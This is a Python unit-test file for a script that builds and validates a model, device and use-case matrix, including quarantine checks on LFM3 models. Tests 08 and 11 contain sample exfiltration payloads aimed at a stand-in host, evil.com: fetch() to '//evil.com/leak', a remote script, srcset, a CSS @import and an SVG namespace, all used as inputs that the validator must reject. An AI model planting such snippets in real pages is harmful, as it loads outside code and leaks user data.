#!/usr/bin/env python3
"""Unit tests for M1 scripts/substrate_model_usecase_matrix.py (100% Python 3.9+ stdlib)."""
from __future__ import annotations

import json
import os
from pathlib import Path
import struct
import subprocess
import sys
import tempfile
import unittest

TESTS_DIR = Path(__file__).resolve().parent
SCRIPTS_DIR = TESTS_DIR.parent
REPO_ROOT = SCRIPTS_DIR.parent
if str(SCRIPTS_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPTS_DIR))

import substrate_model_usecase_matrix as m1  # noqa: E402


class TestSubstrateModelUsecaseMatrix(unittest.TestCase):
    def test_01_provenance_enum_and_normalization(self) -> None:
        self.assertEqual(
            set(m1.PROVENANCE_ENUM),
            {
                "MEASURED_PHYSICAL_BROWSERSTACK",
                "MEASURED_LOCAL_CPU",
                "CALIBRATED_SIM2REAL",
                "ARCHITECTURE_SPEC_BOUNDED",
                "QUARANTINED",
            },
        )
        self.assertEqual(
            m1.normalize_provenance("CONSERVATIVE_SPEC_BOUNDED"),
            "ARCHITECTURE_SPEC_BOUNDED",
        )
        with self.assertRaises(ValueError):
            m1.normalize_provenance("UNKNOWN_PROVENANCE")

    def test_02_models_and_quarantined_lfm3_fail_closed(self) -> None:
        report = m1.build_matrix_report()
        self.assertEqual(m1.validate_report_payload(report), [])
        blob = json.dumps(report["models"]).lower()
        for tok in (
            "functiongemma",
            "mirage",
            "moonshine",
            "ouro-1.4b",
            "ouro-2.6b",
            "nanbeige",
            "medgemma",
            "qwen4",
        ):
            self.assertIn(tok, blob)

        lfm3_rows = [m for m in report["models"] if "lfm3" in m["model_id"].lower()]
        self.assertEqual(len(lfm3_rows), 2)
        for row in lfm3_rows:
            self.assertEqual(row["provenance"], "QUARANTINED")
            self.assertTrue(row["quarantined"] is True)
            for flag in ("recommended", "recommended_for_production", "promoted", "eligible", "local_eligible"):
                self.assertFalse(bool(row[flag]), f"Quarantined row {row['model_id']} had truthy {flag}")

    def test_03_measured_8_devices_exact_tok_s_and_pq_ms(self) -> None:
        report = m1.build_matrix_report()
        devs = {d["device_key"]: d for d in report["measured_devices"]}
        self.assertEqual(len(devs), 8)
        expected = {
            "iPhone 16 Pro Max-18": (251.9, 1.43, "PAIRED_LAN_REQUIRED"),
            "iPad Air 13 2025-18": (249.7, 1.12, "PAIRED_LAN_REQUIRED"),
            "iPhone 16e-18": (171.0, 1.12, "PAIRED_LAN_REQUIRED"),
            "iPhone 15-17": (138.4, 1.09, "PAIRED_LAN_REQUIRED"),
            "Samsung Galaxy S25 Ultra-15.0": (103.8, 2.09, "LOCAL_MMAP_EXPERT_LRU_ELIGIBLE"),
            "Google Pixel 10 Pro-16.0": (72.4, 2.04, "LOCAL_MMAP_EXPERT_LRU_ELIGIBLE"),
            "Samsung Galaxy Tab S10 Plus-15.0": (62.7, 3.49, "LOCAL_MMAP_EXPERT_LRU_ELIGIBLE"),
            "Motorola Moto G71 5G-11.0": (42.3, 5.29, "PAIRED_LAN_REQUIRED"),
        }
        for key, (tok, pq, verdict) in expected.items():
            self.assertIn(key, devs)
            self.assertAlmostEqual(devs[key]["q4_0_270m_tok_s"], tok, places=1)
            self.assertAlmostEqual(devs[key]["mldsa65_verify_ms"], pq, places=2)
            self.assertEqual(devs[key]["qwen4_offload_verdict"], verdict)
            self.assertEqual(devs[key]["ambient_egress_bytes"], 0)
            self.assertEqual(devs[key]["provenance"], "MEASURED_PHYSICAL_BROWSERSTACK")

    def test_04_reconciled_dg1_to_dg12_and_web_memory_caps(self) -> None:
        report = m1.build_matrix_report()
        groups = {g["dg_short_id"]: g for g in report["device_groups"]}
        self.assertEqual(len(groups), 12)
        dg11 = groups["dg11"]
        self.assertEqual(dg11["webgpu_max_buffer_mib"], 128)
        self.assertLessEqual(dg11["avail_ram_mib"], 2048)
        self.assertLessEqual(dg11["total_ram_mib"], 4096)

        dg12 = groups["dg12"]
        self.assertEqual(dg12["wasm_tab_cap_mib"], 1024)
        self.assertLessEqual(dg12["avail_ram_mib"], 1024)
        self.assertLessEqual(dg12["total_ram_mib"], 2048)

    def test_05_studios_novel_usecases_ux_pillars_and_turnaround(self) -> None:
        report = m1.build_matrix_report()
        self.assertEqual(len(report["studios_10"]), 10)
        self.assertEqual(len(report["novel_use_cases_6"]), 6)
        self.assertEqual(sum(u["benchmark_rows"] for u in report["novel_use_cases_6"]), 48)
        self.assertEqual(len(report["ux_pillars_8"]), 8)
        self.assertEqual(report["ux_lora_manifest"]["pack_id"], "lora-ux-smart-forgiving")
        self.assertGreaterEqual(report["ux_lora_manifest"]["train_anchor_share_pct"], 40.0)
        t = report["turnaround_summary"]
        self.assertEqual(t["total_unique_sessions"], 183)
        self.assertEqual(t["concurrency_cap"], 2)
        self.assertLessEqual(t["max_session_duration_s"], 120.0)
        self.assertAlmostEqual(t["core_2dev_batch_wall_p50_s"], 86.0, places=1)
        self.assertAlmostEqual(t["video_clipping_bug"]["observed_mp4_duration_s"], 6.17, places=2)
        self.assertGreater(t["sim2real_prefilter"]["speedup_python_vs_86s"], 10000.0)

    def test_06_render_and_validate_with_stdlib_png_fallback(self) -> None:
        report = m1.build_matrix_report()
        with tempfile.TemporaryDirectory() as tmp:
            tmp_dir = Path(tmp)
            res = m1.render_all_deliverables(report, tmp_dir, force_stdlib_png_fallback=True)
            self.assertEqual(res["renderers"]["matrix_png"], "stdlib_png_fallback")
            self.assertEqual(res["renderers"]["turnaround_png"], "stdlib_png_fallback")
            self.assertEqual(m1.validate_artifacts_on_disk(tmp_dir), [])

    def test_07_cli_render_validate_self_test_and_json_with_out_dir(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_dir = Path(tmp)
            out_dir = tmp_dir / "out"
            art_dir = tmp_dir / "art"
            env = {
                "PATH": os.environ.get("PATH", os.defpath),
                "HOME": os.environ.get("HOME", ""),
                "LANG": "C.UTF-8",
                "PYTHONNOUSERSITE": "1",
                "PYTHONDONTWRITEBYTECODE": "1",
            }
            p1 = subprocess.run(
                [
                    sys.executable,
                    str(SCRIPTS_DIR / "substrate_model_usecase_matrix.py"),
                    "--summary",
                    "--json",
                    "--out-dir",
                    str(out_dir),
                ],
                cwd=str(REPO_ROOT),
                env=env,
                capture_output=True,
                text=True,
                timeout=30,
            )
            self.assertEqual(p1.returncode, 0, p1.stderr)
            parsed = json.loads(p1.stdout)
            self.assertEqual(parsed["schema_version"], m1.SCHEMA_VERSION)
            self.assertTrue((out_dir / "substrate_model_usecase_matrix.json").is_file())

            p2 = subprocess.run(
                [
                    sys.executable,
                    str(SCRIPTS_DIR / "substrate_model_usecase_matrix.py"),
                    "--render",
                    "--validate",
                    "--artifact-dir",
                    str(art_dir),
                    "--json",
                ],
                cwd=str(REPO_ROOT),
                env=env,
                capture_output=True,
                text=True,
                timeout=30,
            )
            self.assertEqual(p2.returncode, 0, p2.stderr or p2.stdout)
            p2_json = json.loads(p2.stdout)
            self.assertTrue(p2_json["validation"]["ok"], p2_json["validation"])

            p3 = subprocess.run(
                [
                    sys.executable,
                    str(SCRIPTS_DIR / "substrate_model_usecase_matrix.py"),
                    "--self-test",
                    "--json",
                ],
                cwd=str(REPO_ROOT),
                env=env,
                capture_output=True,
                text=True,
                timeout=30,
            )
            self.assertEqual(p3.returncode, 0, p3.stderr or p3.stdout)
            p3_json = json.loads(p3.stdout)
            self.assertTrue(p3_json["ok"], p3_json)

    def test_08_validate_blocks_xml_ns_prefix_proto_rel_and_multiline_lfm3(self) -> None:
        # 1. XML namespace prefix bypass must be rejected
        evil_ns_svg = (
            '<svg xmlns="http://www.w3.org/2000/svg.evil.com/exfil" '
            'viewBox="0 0 100 100"><rect width="10" height="10"/></svg>'
        )
        ns_errs = m1.validate_svg_text(evil_ns_svg)
        self.assertTrue(any("disallowed_external_urls" in e for e in ns_errs), ns_errs)

        # 2. Protocol-relative external URLs must be rejected in HTML and SVG
        self.assertTrue(
            m1.find_disallowed_external_urls('<script src="//cdn.example.com/evil.js"></script>', allow_xml_ns=True)
        )
        self.assertTrue(
            m1.find_disallowed_external_urls('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><image href="//evil.example.com/a.png"/></svg>', allow_xml_ns=True)
        )
        self.assertTrue(
            m1.find_disallowed_external_urls('<div style="background:url(//evil.example.com/a.png)"></div>', allow_xml_ns=True)
        )
        # Valid local relative path must still pass cleanly
        self.assertEqual(
            m1.find_disallowed_external_urls(
                '<img src="browserstack_wave9_visual_craft/wave9_real_device_visual_contact_sheet.png"/>',
                allow_xml_ns=True,
            ),
            [],
        )

        # 3. LFM3 quarantine checks in SVG & multi-line Markdown via --validate
        report = m1.build_matrix_report()
        with tempfile.TemporaryDirectory() as tmp:
            tmp_dir = Path(tmp)
            m1.render_all_deliverables(report, tmp_dir, force_stdlib_png_fallback=True)
            self.assertEqual(m1.validate_artifacts_on_disk(tmp_dir), [])

            # Inject LFM3 positive claim into SVG
            svg_p = tmp_dir / "substrate_model_tier_usecase_matrix.svg"
            orig_svg = svg_p.read_text(encoding="utf-8")
            bad_svg = orig_svg.replace(
                "</svg>",
                '<text x="10" y="20">LFM3-1.7B recommended_for_production: true</text></svg>',
            )
            self.assertTrue(m1.validate_svg_text(bad_svg))

            # Inject multi-line LFM3 positive claim into Markdown and verify --validate exits non-zero
            md_p = tmp_dir / "substrate_model_usecase_review.md"
            orig_md = md_p.read_text(encoding="utf-8")
            md_p.write_text(
                orig_md + '\n### Model lfm3-1.7b-base\n\n- "recommended_for_production": true\n',
                encoding="utf-8",
            )
            env = {
                "PATH": os.environ.get("PATH", os.defpath),
                "HOME": os.environ.get("HOME", ""),
                "LANG": "C.UTF-8",
                "PYTHONNOUSERSITE": "1",
                "PYTHONDONTWRITEBYTECODE": "1",
            }
            proc = subprocess.run(
                [
                    sys.executable,
                    str(SCRIPTS_DIR / "substrate_model_usecase_matrix.py"),
                    "--validate",
                    "--artifact-dir",
                    str(tmp_dir),
                ],
                cwd=str(REPO_ROOT),
                env=env,
                capture_output=True,
                text=True,
                timeout=30,
            )
            self.assertNotEqual(proc.returncode, 0, "Multi-line LFM3 promotion should fail --validate")

    def test_09_artifact_dir_override_isolation_no_silent_default_fallback(self) -> None:
        with tempfile.TemporaryDirectory() as empty_dir:
            empty_path = Path(empty_dir)
            report = m1.build_matrix_report(artifact_dir=empty_path)
            ds = report["data_sources"]
            self.assertEqual(ds["real_device_benchmarks"], "calibration_fallback")
            self.assertEqual(ds["qwen4_moe_offload"], "calibration_fallback")
            self.assertEqual(ds["wave9_visual_craft"], "embedded_fallback")

            env = {
                "PATH": os.environ.get("PATH", os.defpath),
                "HOME": os.environ.get("HOME", ""),
                "LANG": "C.UTF-8",
                "PYTHONNOUSERSITE": "1",
                "PYTHONDONTWRITEBYTECODE": "1",
                "SUBSTRATE_ARTIFACT_DIR": empty_dir,
            }
            proc = subprocess.run(
                [
                    sys.executable,
                    str(SCRIPTS_DIR / "substrate_model_usecase_matrix.py"),
                    "--summary",
                    "--json",
                ],
                cwd=str(REPO_ROOT),
                env=env,
                capture_output=True,
                text=True,
                timeout=30,
            )
            self.assertEqual(proc.returncode, 0, proc.stderr)
            parsed = json.loads(proc.stdout)
            self.assertEqual(parsed["data_sources"]["real_device_benchmarks"], "calibration_fallback")
            self.assertEqual(parsed["data_sources"]["qwen4_moe_offload"], "calibration_fallback")
            self.assertEqual(parsed["data_sources"]["wave9_visual_craft"], "embedded_fallback")

    def test_10_stdlib_png_fallback_dimensions_ampersand_and_nanbeige_clarity(self) -> None:
        self.assertIn("&", m1._FONT_5X7)
        buf = bytearray(b"\x00\x00\x00\xff" * (32 * 32))
        m1._draw_text(buf, 32, 32, 2, 2, "&", (255, 255, 255, 255), scale=2)
        self.assertTrue(any(buf[i] == 255 for i in range(0, len(buf), 4)), "'&' glyph drew no pixels")

        report = m1.build_matrix_report()
        nanb = next(m for m in report["models"] if m["model_id"] == "nanbeige4.3-3b-qat-hawq")
        self.assertEqual(nanb["active_ram_mib"], 2149.7)
        self.assertEqual(nanb["min_ram_mib"], 3200)
        self.assertEqual(nanb["pinned_safetensors_mib"], 3722.98)
        self.assertEqual(nanb["pinned_catalog_min_ram_mib"], 8192)

        with tempfile.TemporaryDirectory() as tmp:
            tmp_dir = Path(tmp)
            res = m1.render_all_deliverables(report, tmp_dir, force_stdlib_png_fallback=True)
            self.assertEqual(res["renderers"]["matrix_png"], "stdlib_png_fallback")
            matrix_bytes = (tmp_dir / "substrate_model_tier_usecase_matrix.png").read_bytes()
            turn_bytes = (tmp_dir / "substrate_browserstack_turnaround_chart.png").read_bytes()
            mw, mh = struct.unpack(">II", matrix_bytes[16:24])
            tw, th = struct.unpack(">II", turn_bytes[16:24])
            self.assertEqual((mw, mh), (1600, 1080))
            self.assertEqual((tw, th), (1600, 960))

    def test_11_validate_closes_same_line_container_md_depth_and_proto_rel_edges(self) -> None:
        # 1. Same-line closing container tags with multiline LFM3 promotion must fail
        container_vectors = [
            "<h3>LFM3-1.7B</h3>\n<p>recommended_for_production: true</p></div>",
            "<tr><td>LFM3-1.7B</td>\n<td>recommended_for_production: true</td></tr>",
            "<section><h2>LFM3-1.7B</h2>\n<p>recommended_for_production: true</p></section>",
            "<div>LFM3-Omni-2B\npromoted: true</div>",
            (
                '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100">'
                '<text x="10" y="20">LFM3-1.7B</text>\n'
                '<text x="10" y="40">recommended_for_production: true</text></svg>'
            ),
        ]
        for vec in container_vectors:
            errs = m1.validate_lfm3_quarantine_text(vec, "edge")
            self.assertTrue(errs, f"Expected LFM3 rejection for: {vec!r}")

        # 2. Markdown deeper subheading inherits active LFM3 scope; equal-level closes it
        md_deeper = '### Model lfm3-1.7b-base\n#### Deployment\n- "recommended_for_production": true\n'
        self.assertTrue(m1.validate_lfm3_quarantine_text(md_deeper, "review_md"))

        md_closed_by_sibling = (
            '### Model lfm3-1.7b-base\n- quarantined (not promoted)\n'
            '### Model functiongemma-270m\n- "recommended_for_production": true\n'
        )
        self.assertEqual(m1.validate_lfm3_quarantine_text(md_closed_by_sibling, "review_md"), [])

        # 3. Protocol-relative srcset, JS fetch(), CSS @import, and safe exemptions
        for bad_snippet in (
            '<img srcset="//evil.com/x 1x"/>',
            '<img srcset="local.png 1x, //evil.com/x 2x"/>',
            '<script>fetch("//evil.com/leak")</script>',
            "<style>@import \"//evil.com/evil.css\";</style>",
            "[exfil](//evil.com/leak)",
        ):
            self.assertTrue(
                m1.find_disallowed_external_urls(bad_snippet, allow_xml_ns=True),
                f"Expected disallowed external URL for: {bad_snippet!r}",
            )

        for safe_snippet in (
            "<script>// just a JS comment mentioning example.com</script>",
            '<img srcset="local.png 1x, local@2x.png 2x"/>',
            '<script>fetch("//127.0.0.1:8080/local")</script>',
            '<img srcset="//192.168.1.10/x 1x"/>',
            '<text x="0" y="0">//assets/icon.svg</text>',
        ):
            self.assertEqual(
                m1.find_disallowed_external_urls(safe_snippet, allow_xml_ns=True),
                [],
                f"Unexpected false positive for: {safe_snippet!r}",
            )

        # 4. End-to-end CLI --validate rejects HTML srcset/fetch/@import, MD external URL, and same-line </div>
        report = m1.build_matrix_report()
        env = {
            "PATH": os.environ.get("PATH", os.defpath),
            "HOME": os.environ.get("HOME", ""),
            "LANG": "C.UTF-8",
            "PYTHONNOUSERSITE": "1",
            "PYTHONDONTWRITEBYTECODE": "1",
        }
        with tempfile.TemporaryDirectory() as tmp:
            tmp_dir = Path(tmp)
            m1.render_all_deliverables(report, tmp_dir, force_stdlib_png_fallback=True)
            self.assertEqual(m1.validate_artifacts_on_disk(tmp_dir), [])

            html_p = tmp_dir / "substrate_usecase_visual_review.html"
            md_p = tmp_dir / "substrate_model_usecase_review.md"
            orig_html = html_p.read_text(encoding="utf-8")
            orig_md = md_p.read_text(encoding="utf-8")

            # HTML: same-line </div> LFM3 smuggling + srcset + fetch + @import
            for payload in (
                '<div class="card"><h3>LFM3-1.7B</h3>\n<p>recommended_for_production: true</p></div>',
                '<img srcset="//evil.com/x 1x"/>',
                '<script>fetch("//evil.com/leak")</script>',
                '<style>@import "//evil.com/evil.css";</style>',
            ):
                html_p.write_text(orig_html.replace("</body>", f"{payload}</body>"), encoding="utf-8")
                self.assertTrue(
                    m1.validate_artifacts_on_disk(tmp_dir),
                    f"validate_artifacts_on_disk failed to reject HTML payload: {payload!r}",
                )
            html_p.write_text(orig_html, encoding="utf-8")

            # MD: external URL in review_md must fail CLI --validate with rc != 0
            md_p.write_text(orig_md + "\nSee https://evil.com/leak for details.\n", encoding="utf-8")
            proc = subprocess.run(
                [
                    sys.executable,
                    str(SCRIPTS_DIR / "substrate_model_usecase_matrix.py"),
                    "--validate",
                    "--artifact-dir",
                    str(tmp_dir),
                ],
                cwd=str(REPO_ROOT),
                env=env,
                capture_output=True,
                text=True,
                timeout=30,
            )
            self.assertNotEqual(proc.returncode, 0, "External URL in review_md should fail --validate")


if __name__ == "__main__":
    unittest.main()
